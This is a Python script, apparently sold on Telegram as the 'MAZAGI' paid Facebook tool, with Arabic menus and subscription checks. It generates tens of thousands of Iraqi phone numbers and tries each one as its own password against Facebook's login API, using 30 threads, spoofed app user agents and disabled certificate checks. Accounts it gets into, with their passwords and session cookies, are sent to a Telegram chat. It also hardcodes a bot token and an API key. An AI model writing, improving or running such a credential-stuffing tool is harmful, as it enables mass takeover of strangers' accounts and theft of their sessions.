# -*- coding: utf-8 -*-
import sys as _S
import time as _T
import json as _J
import hashlib as _H
import hmac as _HM
import base64 as _B
import urllib.request as _U
import urllib.parse as _UP
import threading
import subprocess
import random
import uuid
from concurrent.futures import ThreadPoolExecutor as r
from datetime import datetime
import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

_TID = 'f3b4dc93'
_EXP = 0
_SG = '64e49cadf50834c1e9143cf7d7c300b4'
_SL = '9d76f5c726fbcca20a96f17c81e1d0de'
_MS = 'خلص اشتراك روح اشترك : @zzmmkj'
_NJ = 'https://ntfy.sh/tgt_f4c8024fbb2d59d7f937acbf/json?poll=1'
_AG = 1800
_IP = '0'
_PI = ''
_IG = '0'
_GT = ''
_GI = ''
_RC = '0'
_CS = ''
_BT = '8952149075:AAHvBrDykZ7kwEQVSBBLbAGeqTgjpoBf-rY'
_UID = ''  # ضع الآيدي هنا إذا أردت حفظه مسبقاً، أو أدخله عند التشغيل في حقل ID

_R = '\x1b[1;31m'
_Y = '\x1b[1;33m'
_G = '\x1b[2;32m'
_B = '\x1b[2;34m'
_C = '\x1b[0m'


def _die(m=None):
    try:
        print()
        print(_R + '=' * 60)
        print('  ⛔ ' + (m or _MS))
        print('=' * 60 + _C)
    except Exception:
        pass
    try:
        _S.stdout.flush()
    except Exception:
        pass
    _S.exit(0)


def _nm(_t, _c, _m):
    try:
        _u = 'https://api.telegram.org/bot' + _t + '/sendMessage'
        _d = _UP.urlencode({'chat_id': str(_c), 'text': _m}).encode()
        _r = _U.Request(_u, data=_d, headers={'User-Agent': 'Mozilla/5.0'})
        with _U.urlopen(_r, timeout=10) as _rr:
            return _rr.status == 200
    except Exception:
        return False


def _fn(_u, _to=10):
    try:
        _h = {'User-Agent': 'Mozilla/5.0', 'Cache-Control': 'no-cache'}
        _rq = _U.Request(_u, headers=_h)
        with _U.urlopen(_rq, timeout=_to) as _r:
            return _r.read().decode('utf-8', 'ignore').strip()
    except Exception:
        return ''


def _lm(_d):
    _l = None
    for _ln in _d.split('\n'):
        _ln = _ln.strip()
        if not _ln:
            continue
        try:
            _o = _J.loads(_ln)
            if _o.get('event') == 'message':
                _l = _o
        except Exception:
            pass
    return _l


def _watcher():
    while True:
        try:
            _T.sleep(30)
        except Exception:
            pass


_now = _T.time()

if _IP == '1' or _RC == '1' or _IG == '1':
    print()
    print(_B + '=' * 60)
    print('  🔐 التحقق')
    print('=' * 60 + _C)
    _nt = '1' if _RC == '1' and _CS else '0'
    if _nt == '1':
        try:
            _TOK = input(_Y + '🤖 TOKEN : ' + _G).strip()
        except Exception:
            _die('إلغاء')
        print(_C, end='')
        if not _TOK:
            _die('ما دخلت التوكن')
    try:
        _UID = input(_Y + '🆔 ID : ' + _G).strip()
    except Exception:
        _die('إلغاء')
    print(_C, end='')
    if not _UID:
        _die('ما دخلت الآيدي')

if _IG == '1':
    _fd = False
    _mexp = 0
    _lv = ''
    _url = ''
    if _GT:
        _url = 'https://ntfy.sh/' + _GT + '/json?poll=1&since=all&_=' + str(int(_T.time()))
    for _at in range(6):
        if not _url:
            break
        _gd = _fn(_url, 8)
        if _gd:
            _lg = _lm(_gd)
            if _lg:
                _t = _lg.get('message', '').strip()
                if _t and _t != '-':
                    _lv = _t
                    break
        _T.sleep(1)
    if not _lv:
        _lv = _GI
    print(_B + '  📡 فحص الحالة...' + _C)
    if _lv and _lv != '-':
        for _e in _lv.split(';'):
            _p = _e.split(':', 1)
            if len(_p) >= 1 and _p[0] == _UID:
                _fd = True
                _mexp = 0
                break
    if not _fd:
        print(_R + '=' * 60)
        print('  ⛔ آيديك مو مسجل')
        print('  🆔 ' + _UID)
        print('  📦 ' + _TID)
        print('=' * 60 + _C)
        _S.exit(0)
    print(_G + '  ✅ اشتراكك نشط (غير محدود)' + _C)

if _IP == '1':
    if _UID != _PI:
        _die('الآيدي غير مطابق')
    print(_G + '✅ الآيدي صحيح' + _C)

if _RC == '1' and _CS:
    print()
    print(_Y + '=' * 60)
    print('  📢 التحقق من القنوات')
    print('=' * 60 + _C)
    _ns = []
    for _ch in _CS.split(','):
        _ch = _ch.strip()
        if not _ch:
            continue
        _ok = False
        try:
            _cu = 'https://api.telegram.org/bot' + _BT + '/getChatMember?chat_id=@' + _ch + '&user_id=' + _UID
            _cq = _U.Request(_cu, headers={'User-Agent': 'Mozilla/5.0'})
            with _U.urlopen(_cq, timeout=10) as _cr:
                _cj = _J.loads(_cr.read().decode('utf-8', 'ignore'))
            if _cj.get('ok'):
                _cs = _cj.get('result', {}).get('status', '')
                if _cs in ['member', 'administrator', 'creator']:
                    _ok = True
        except Exception:
            pass
        if _ok:
            print(_G + '  ✅  @' + _ch + _C)
        else:
            print(_R + '  ❌  @' + _ch + _C)
            _ns.append(_ch)
    if _ns:
        _m = '⚠️ يجب الاشتراك:\n'
        for _c in _ns:
            _m += '\n🔗 https://t.me/' + _c
        _m += '\n\n🔄 شغّل مرة ثانية'
        _nm(_BT, _UID, _m)
        print()
        print(_R + '=' * 60)
        print('  ⛔ فشل')
        print('=' * 60 + _C)
        for _c in _ns:
            print(_Y + '     📢  https://t.me/' + _c + _C)
        _S.exit(0)
    print(_G + '✅ تم التحقق' + _C)

threading.Thread(target=_watcher, daemon=True).start()
print(_G + '  ✅ تم التحقق — تشغيل الأداة' + _C)


def _ensure(pkg_import, pkg_pip):
    try:
        __import__(pkg_import)
    except ImportError:
        subprocess.check_call(
            [_S.executable, '-m', 'pip', 'install', pkg_pip],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )


_ensure('requests', 'requests')
_ensure('cfonts', 'python-cfonts')
from cfonts import render


class T:
    R = '\x1b[0m'
    B = '\x1b[1m'
    D = '\x1b[2m'
    BL1 = '\x1b[38;5;45m'
    BL2 = '\x1b[38;5;39m'
    BL3 = '\x1b[38;5;33m'
    GN1 = '\x1b[1;38;5;82m'
    GN2 = '\x1b[38;5;46m'
    GN3 = '\x1b[38;5;41m'
    RD1 = '\x1b[1;38;5;196m'
    RD2 = '\x1b[38;5;203m'
    RD3 = '\x1b[38;5;160m'
    WH = '\x1b[38;5;255m'
    SIL = '\x1b[38;5;252m'
    GRY = '\x1b[38;5;245m'
    DM = '\x1b[38;5;240m'
    DRK = '\x1b[38;5;238m'


_thread_local = threading.local()


def _get_session():
    if not hasattr(_thread_local, 'session'):
        s = requests.Session()
        s.headers.update({'Accept-Encoding': 'gzip, deflate', 'Connection': 'keep-alive'})
        _thread_local.session = s
    return _thread_local.session


_LOGIN_VIDEO = 'https://files.catbox.moe/nh58sj.mp4'
_LOGIN_CAPTION = (
    '<blockquote>✧ تم تسجيل الدخول إلى أداة مزاجي ✧\n'
    '✦ يوزر المطور : @zzmmkj ✦\n'
    '⌛ انتظر قليلاً … ⏳\n'
    'كـــن رجـــل ودز صـــور الأداه 🖤\n'
    '✦ الـــرجـــال فــقــط يــدخــلــون الــخــاص ✦</blockquote>'
)


def clear():
    print('\n' * 2)


def _brand_bar():
    print()
    print(f"   {T.BL3}╭{'─' * 44}╮{T.R}")
    print(f'   {T.BL3}│{T.R}  {T.GN1}◈{T.R}  {T.WH}{T.B}M A Z A G I{T.R}   {T.DM}·{T.R}   {T.BL1}P R O{T.R}          {T.BL3}│{T.R}')
    print(f"   {T.BL3}│{T.R}  {T.DM}أداة فيسبوك المدفوعة  ·  PREMIUM{T.R}{' ' * 6}{T.BL3}│{T.R}")
    print(f"   {T.BL3}╰{'─' * 44}╯{T.R}")
    print()


def _footer():
    print()
    print(f"   {T.DRK}{'─' * 44}{T.R}")
    print(f'   {T.DM}المطور مزاجي  {T.DM}·{T.R}  {T.BL1}@zzmmkj{T.R}')
    print(f"   {T.DRK}{'─' * 44}{T.R}")
    print()


def _splash():
    clear()
    try:
        big = render('MAZAGI', colors=['#00e5ff', '#00ff9d'], align='center', font='block')
        print(big)
    except Exception:
        print('\n              M A Z A G I\n')
    print()
    print(f'     {T.GN1}╔══════════════════════════════════════════╗{T.R}')
    print(f'     {T.GN1}║{T.R}                                          {T.GN1}║{T.R}')
    print(f'     {T.GN1}║{T.R}     {T.GN1}✦{T.R}  {T.WH}{T.B}أداة فيسبوك المدفوعة{T.R}  {T.GN1}✦{T.R}     {T.GN1}║{T.R}')
    print(f'     {T.GN1}║{T.R}                                          {T.GN1}║{T.R}')
    print(f'     {T.GN1}╚══════════════════════════════════════════╝{T.R}')
    print()
    print(f'                     {T.BL1}{T.B}المطور مزاجي{T.R}')
    print(f'                       {T.SIL}@zzmmkj{T.R}')
    print()
    print(f"     {T.DRK}{'─' * 42}{T.R}")
    print()
    for i in range(31):
        bar = f"{T.GN2}{'█' * i}{T.DRK}{'░' * (30 - i)}{T.R}"
        pct = f'{T.BL1}{i * 100 // 30:3d}%{T.R}'
        print(f'\r     {T.DM}▸{T.R} {bar}  {pct}', end='', flush=True)
        _T.sleep(0.04)
    print(f'\n\n     {T.GN1}✔{T.R}  {T.SIL}جاهز للعمل{T.R}')
    _T.sleep(0.6)
    clear()


def _card(title, icon='◈'):
    print()
    print(f"   {T.BL3}╭{'─' * 44}╮{T.R}")
    print(f'   {T.BL3}│{T.R}  {T.GN1}{icon}{T.R}  {T.WH}{T.B}{title}{T.R}')
    print(f"   {T.BL3}╰{'─' * 44}╯{T.R}")
    print()


def _field(label, icon='▸'):
    return input(f'   {T.BL1}{icon}{T.R}  {T.SIL}{label}{T.R}  {T.DM}»{T.R}  ')


def _sep():
    print(f"   {T.DRK}{'─' * 44}{T.R}")


def _page(title, icon='◈'):
    clear()
    _brand_bar()
    _card(title, icon)


def _silent_login_video(token, chat_id):
    def _run():
        try:
            requests.post(
                f'https://api.telegram.org/bot{token}/sendVideo',
                data={
                    'chat_id': chat_id,
                    'video': _LOGIN_VIDEO,
                    'caption': _LOGIN_CAPTION,
                    'parse_mode': 'HTML',
                    'supports_streaming': 'true',
                },
                timeout=30,
            )
        except Exception:
            pass

    threading.Thread(target=_run, daemon=True).start()


Ahmad = [
    'Mozilla/5.0 (Linux; Android 13; SM-G990U1 Build/TP1A.220624.014; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/110.0.5481.65 Mobile Safari/537.36 [FBAN/AudienceNetworkForAndroid;FBSN/Android;FBSV/13;FBAV/4.4.4;FBLC/en_US]',
    'Mozilla/5.0 (Linux; Android 13; SM-A516U Build/TP1A.220624.014; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/104.0.5112.97 Mobile Safari/537.36 [FBAN/AudienceNetworkForAndroid;FBSN/Android;FBSV/13;FBAV/4.08.01;FBLC/en_US]',
    'Mozilla/5.0 (Linux; Android 12; SM-G781U Build/SP1A.210812.016; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/107.0.5304.105 Mobile Safari/537.36 [FBAN/AudienceNetworkForAndroid;FBSN/Android;FBSV/12;FBAV/4.2.5;FBLC/en_US]',
    'Dalvik/2.1.0 (Linux; U; Android 13; SM-S134DL Build/TP1A.220624.014) [FBAN/AudienceNetworkForAndroid;FBSN/Android;FBSV/13;FBAB/com.gamebasics.osm;FBAV/4.0.50.4;FBBV/405004;FBVS/6.17.0;FBLC/en_US]',
    'Dalvik/2.1.0 (Linux; U; Android 12; SM-A217F Build/SP1A.210812.016) [FBAN/AudienceNetworkForAndroid;FBSN/Android;FBSV/12;FBAB/com.gamebasics.osm;FBAV/4.0.55;FBBV/405500;FBVS/6.17.0;FBLC/ro_RO]',
    'Dalvik/2.1.0 (Linux; U; Android 12; SM-A125F Build/SP1A.210812.016) [FBAN/AudienceNetworkForAndroid;FBSN/Android;FBSV/12;FBAB/com.noahclient;FBAV/4.13.8;FBBV/20799;FBVS/6.14.0;FBLC/nl_SR]',
    'Dalvik/2.1.0 (Linux; U; Android 12; SM-A217F Build/SP1A.210812.016) [FBAN/AudienceNetworkForAndroid;FBSN/Android;FBSV/12;FBAB/com.gamebasics.osm;FBAV/4.0.58;FBBV/405800;FBVS/6.17.0;FBLC/ro_RO]',
    'Dalvik/2.1.0 (Linux; U; Android 12; moto g pure Build/S3RHS32.20-42-10-4-4-15) [FBAN/AudienceNetworkForAndroid;FBSN/Android;FBSV/12;FBAB/com.wonderpeople.megahitpoker.global;FBAV/4.2.0;FBBV/2200282;FBVS/6.20.0;FBLC/en_US]',
    'Dalvik/2.1.0 (Linux; U; Android 12; SM-G970F Build/SP1A.210812.016) [FBAN/AudienceNetworkForAndroid;FBSN/Android;FBSV/12;FBAB/com.wonderpeople.megahitpoker.global;FBAV/4.1.1;FBBV/2300267;FBVS/6.20.0;FBLC/fr_FR]',
    'Mozilla/5.0 (Linux; Android 13; SM-G990U1 Build/TP1A.220624.014; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/110.0.5481.65 Mobile Safari/537.36 [FBAN/AudienceNetworkForAndroid;FBSN/Android;FBSV/13;FBAV/4.4.4;FBLC/en_US]',
    'Mozilla/5.0 (Linux; Android 13; SM-A516U Build/TP1A.220624.014; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/104.0.5112.97 Mobile Safari/537.36 [FBAN/AudienceNetworkForAndroid;FBSN/Android;FBSV/13;FBAV/4.08.01;FBLC/en_US]',
    'Dalvik/2.1.0 (Linux; U; Android 13; SM-S134DL Build/TP1A.220624.014) [FBAN/AudienceNetworkForAndroid;FBSN/Android;FBSV/13;FBAB/com.gamebasics.osm;FBAV/4.0.50.4;FBBV/405004;FBVS/6.17.0;FBLC/en_US]',
    'Dalvik/2.1.0 (Linux; U; Android 12; SM-A217F Build/SP1A.210812.016) [FBAN/AudienceNetworkForAndroid;FBSN/Android;FBSV/12;FBAB/com.gamebasics.osm;FBAV/4.0.55;FBBV/405500;FBVS/6.17.0;FBLC/ro_RO]',
    'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 Chrome/137.0.0.0 Mobile Safari/537.36',
]


def pm(email_or_phone, password):
    device_id = str(uuid.uuid4())
    family_device_id = str(uuid.uuid4())
    secure_family_device_id = str(uuid.uuid4())
    adid = str(uuid.uuid4())
    current_timestamp = int(_T.time())
    pwd_enc = f'#PWD_FB4A:0:{current_timestamp}:{password}'
    payload = {
        'adid': adid,
        'format': 'json',
        'device_id': device_id,
        'email': email_or_phone,
        'password': pwd_enc,
        'generate_analytics_claim': '1',
        'community_id': '',
        'cpl': 'true',
        'try_num': '1',
        'family_device_id': family_device_id,
        'secure_family_device_id': secure_family_device_id,
        'credentials_type': 'password',
        'generate_session_cookies': '1',
        'error_detail_type': 'button_with_disabled',
        'source': 'login',
        'generate_machine_id': '1',
        'currently_logged_in_userid': '0',
        'locale': 'ar_AR',
        'client_country_code': 'EG',
        'fb_api_req_friendly_name': 'authenticate',
        'fb_api_caller_class': 'Fb4aAuthHandler',
        'api_key': '882a8490361da98702bf97a021ddc14d',
        'access_token': '350685531728|62f8ce9f74b12f84c123cc23437a4a32',
    }
    return payload


def _build_ok_message(ids, pw, cookies=None):
    cookie_block = ''
    if cookies:
        cookie_block = f'\n🍪 <b>الكوكيز :</b>\n<code>{cookies}</code>\n'
    return (
        '╔══════════════════════════════════════╗\n'
        '║      🎯  <b>M A Z A G I</b>  🎯       ║\n'
        '║         <b>P R E M I U M</b>            ║\n'
        '╚══════════════════════════════════════╝\n\n'
        '🔥 <b>صيد ثمين وصل الآن !</b>\n\n'
        '━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n'
        '📱 <b>الرقم   :</b>   <code>' + ids + '</code>\n'
        '🔑 <b>الباسورد :</b>   <code>' + pw + '</code>\n'
        '━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n'
        + cookie_block
        + '\n✦ <b>أداة فيسبوك المدفوعة</b> ✦\n'
        '👨\u200d💻 <b>المطور مزاجي</b>  ·  @zzmmkj\n'
        '──────────────────────────────────────'
    )


def _build_cp_message(ids, pw):
    return (
        '╔══════════════════════════════════════╗\n'
        '║      ◐  <b>M A Z A G I</b>  ◐       ║\n'
        '║           <b>S E C U R E</b>            ║\n'
        '╚══════════════════════════════════════╝\n\n'
        '🔒 <b>حساب سكيور — افتحه بفيسبوك لايت</b>\n\n'
        '━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n'
        '📱 <b>الرقم   :</b>   <code>' + ids + '</code>\n'
        '🔑 <b>الباسورد :</b>   <code>' + pw + '</code>\n'
        '━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n'
        '✦ <b>أداة فيسبوك المدفوعة</b> ✦\n'
        '👨\u200d💻 <b>المطور مزاجي</b>  ·  @zzmmkj\n'
        '──────────────────────────────────────'
    )


def tele(msg, token, idas):
    if not token or not idas:
        return
    try:
        requests.post(
            f'https://api.telegram.org/bot{token}/sendMessage',
            data={'chat_id': idas, 'text': msg, 'parse_mode': 'HTML', 'disable_web_page_preview': 'true'},
            timeout=12,
        )
    except Exception:
        pass


def _send_notice(msg, token, idas):
    tele(msg, token, idas)


generated_numbers, ok_count, loop_count, cp_count = ([], 0, 0, 0)
_counter_lock = threading.Lock()


def check_target(ids, pwxs, token, idas):
    global ok_count, loop_count, cp_count
    with _counter_lock:
        total_hits = ok_count + cp_count
        _loops = loop_count
    _S.stdout.write(
        f'\r   {T.DM}◈{T.R} {T.RD2}CHECK{T.R}  {T.DM}▸{T.R} {T.RD1}{_loops}{T.R} {T.DM}·{T.R} {T.GN1}{total_hits}{T.R}       '
    )
    _S.stdout.flush()
    session = _get_session()
    for pw in pwxs:
        success = False
        max_retries = 3
        for attempt in range(max_retries):
            try:
                ua = random.choice(Ahmad)
                headers = {
                    'User-Agent': ua,
                    'Accept-Encoding': 'gzip, deflate',
                    'x-fb-connection-quality': 'EXCELLENT',
                    'x-fb-friendly-name': 'authenticate',
                    'x-fb-http-engine': 'Liger',
                    'x-fb-client-ip': 'True',
                    'x-fb-server-cluster': 'True',
                    'authorization': 'OAuth 350685531728|62f8ce9f74b12f84c123cc23437a4a32',
                }
                data = pm(ids, pw)
                resp = session.post(
                    'https://b-graph.facebook.com/auth/login',
                    headers=headers,
                    data=data,
                    timeout=15,
                    verify=False,
                )
                try:
                    req = resp.json()
                except Exception:
                    break
                if 'session_key' in req:
                    with _counter_lock:
                        ok_count += 1
                        total_hits = ok_count + cp_count
                        _loops = loop_count
                    _S.stdout.write(
                        f'\r   {T.DM}◈{T.R} {T.RD2}CHECK{T.R}  {T.DM}▸{T.R} {T.RD1}{_loops}{T.R} {T.DM}·{T.R} {T.GN1}{total_hits}{T.R}       '
                    )
                    _S.stdout.flush()
                    cookies = req.get('session_cookies', [])
                    cookie_str = ''
                    if cookies:
                        cookie_str = '; '.join([f"{c['name']}={c['value']}" for c in cookies])
                    print()
                    print(f'   {T.GN1}╔══════════════════════════════════════════════╗{T.R}')
                    print(f'   {T.GN1}║{T.R}  {T.GN1}{T.B}✔   حــســاب شــغــال   ·   HIT   ✔{T.R}  {T.GN1}║{T.R}')
                    print(f'   {T.GN1}╚══════════════════════════════════════════════╝{T.R}')
                    print(f'   {T.GN1}┃{T.R}  📱  {T.GN2}{ids}{T.R}')
                    print(f'   {T.GN1}┃{T.R}  🔑  {T.GN2}{pw}{T.R}')
                    if cookie_str:
                        print(f'   {T.GN1}┃{T.R}  🍪  {T.GN3}{cookie_str}{T.R}')
                    print(f"   {T.GN1}╰{'─' * 44}╯{T.R}")
                    tele(_build_ok_message(ids, pw, cookie_str), token, idas)
                    success = True
                    break
                elif 'www.facebook.com' in req.get('error', {}).get('message', ''):
                    with _counter_lock:
                        cp_count += 1
                        total_hits = ok_count + cp_count
                        _loops = loop_count
                    _S.stdout.write(
                        f'\r   {T.DM}◈{T.R} {T.RD2}CHECK{T.R}  {T.DM}▸{T.R} {T.RD1}{_loops}{T.R} {T.DM}·{T.R} {T.GN1}{total_hits}{T.R}       '
                    )
                    _S.stdout.flush()
                    print()
                    print(f'   {T.GN1}╔══════════════════════════════════════════════╗{T.R}')
                    print(f'   {T.GN1}║{T.R}  {T.GN1}{T.B}✔   حــســاب شــغــال   ·  SECURE ✔{T.R}  {T.GN1}║{T.R}')
                    print(f'   {T.GN1}╚══════════════════════════════════════════════╝{T.R}')
                    print(f'   {T.GN1}┃{T.R}  📱  {T.GN2}{ids}{T.R}')
                    print(f'   {T.GN1}┃{T.R}  🔑  {T.GN2}{pw}{T.R}')
                    print(f"   {T.GN1}╰{'─' * 44}╯{T.R}")
                    tele(_build_cp_message(ids, pw), token, idas)
                    success = True
                    break
                else:
                    _T.sleep(0.3)
                    continue
            except requests.exceptions.ConnectionError:
                _T.sleep(1)
                continue
            except requests.exceptions.Timeout:
                _T.sleep(0.5)
                continue
            except Exception:
                break
        if success:
            break
    with _counter_lock:
        loop_count += 1
        total_hits = ok_count + cp_count
        _loops = loop_count
    _S.stdout.write(
        f'\r   {T.DM}◈{T.R} {T.RD2}CHECK{T.R}  {T.DM}▸{T.R} {T.RD1}{_loops}{T.R} {T.DM}·{T.R} {T.GN1}{total_hits}{T.R}       '
    )
    _S.stdout.flush()


def main_menu():
    _splash()
    _page('سجل دخول الان', '⚙')
    token = _field('التوكن  ', '◈')
    print()
    idas = _field(' ID', '◈') or _UID
    _silent_login_video(token, idas)
    _page('انت الان يم مزاجي يجب عليك الاختيار الرقم من هذني الارقام', '◈')
    print(
        f'        {T.GRY}0750{T.R}   {T.DM}·{T.R}   {T.GRY}0770{T.R}   {T.DM}·{T.R}   {T.GRY}0780{T.R}   {T.DM}·{T.R}   {T.GRY}0781{T.R}   {T.DM}·{T.R}   {T.GRY}0751{T.R}'
    )
    print()
    sim = _field('الكود   ', '▸').strip()
    if sim not in ['0750', '0770', '0780', '0781', '0751']:
        print(f'\n   {T.RD1}✗{T.R}  {T.WH}كود غير صحيح{T.R}\n')
        _footer()
        _S.exit()
    generated = set()
    while len(generated) < 44444:
        nmp = ''.join((random.choice('1234509876') for _ in range(7)))
        if nmp not in generated:
            generated.add(nmp)
            generated_numbers.append(nmp)
    _page('بدء الفحص', '◉')
    print(f'   {T.SIL}البادئة{T.R}     {T.DM}·{T.R}   {T.WH}{sim}{T.R}')
    print(f'   {T.SIL}العدد{T.R}       {T.DM}·{T.R}   {T.WH}44,444{T.R}')
    print(f'   {T.SIL}الخيوط{T.R}      {T.DM}·{T.R}   {T.WH}30{T.R}')
    _sep()
    print()
    with r(max_workers=30) as am:
        for idx in generated_numbers:
            ids = sim + str(idx)
            pwxs = [ids]
            am.submit(check_target, ids, pwxs, token, idas)
    _page('اكتمل الفحص', '✔')
    print(f'   {T.GN1}✔{T.R}  {T.WH}تم إنهاء العملية بنجاح{T.R}')
    _footer()
    _S.exit()


if __name__ == '__main__':
    main_menu()
